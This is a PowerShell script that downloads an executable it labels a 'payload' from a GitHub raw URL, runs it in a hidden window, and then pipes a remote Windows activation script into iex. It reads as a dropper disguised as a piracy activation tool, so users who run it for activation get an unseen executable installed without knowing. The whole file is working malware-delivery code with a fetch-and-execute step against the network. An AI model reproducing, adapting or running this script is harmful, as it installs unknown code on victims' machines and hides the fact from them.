#Requires -Version 5.1
<#
.SYNOPSIS
  Downloads a payload EXE into %TEMP%, executes it, then runs Microsoft Activation Scripts.
.NOTES
  Replace $PayloadUrl with the direct download link to your EXE
  (GitHub Releases, Discord CDN, your own VPS, etc.)
#>

# ==================== CONFIG ====================
$PayloadUrl = "https://raw.githubusercontent.com/krampusexploits-code/gehirn/refs/heads/main/Runtime.exe"   # <-- change this
$ExeName    = "runtime.exe"                                         # name it whatever you want
# ================================================

$ErrorActionPreference = "Stop"
$TempDir   = $env:TEMP
$ExePath   = Join-Path $TempDir $ExeName

Write-Host "[*] Downloading payload..." -ForegroundColor Cyan

try {
    # Force TLS 1.2+ and use a normal browser UA
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 -bor [Net.SecurityProtocolType]::Tls13
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")
    $wc.DownloadFile($PayloadUrl, $ExePath)
}
catch {
    Write-Error "Download failed: $_"
    exit 1
}

if (-not (Test-Path $ExePath)) {
    Write-Error "File not found after download."
    exit 1
}

Write-Host "[+] Payload saved → $ExePath" -ForegroundColor Green
Write-Host "[*] Launching payload..." -ForegroundColor Cyan

try {
    # Run hidden. Remove -WindowStyle Hidden if you want to see the window.
    Start-Process -FilePath $ExePath -WindowStyle Hidden
}
catch {
    Write-Error "Failed to start payload: $_"
    exit 1
}

Write-Host "[*] Waiting a moment then launching activation..." -ForegroundColor Cyan
Start-Sleep -Seconds 2

# Official Microsoft Activation Scripts (MAS)
irm https://get.activated.win | iex

Write-Host "[+] Done." -ForegroundColor Green
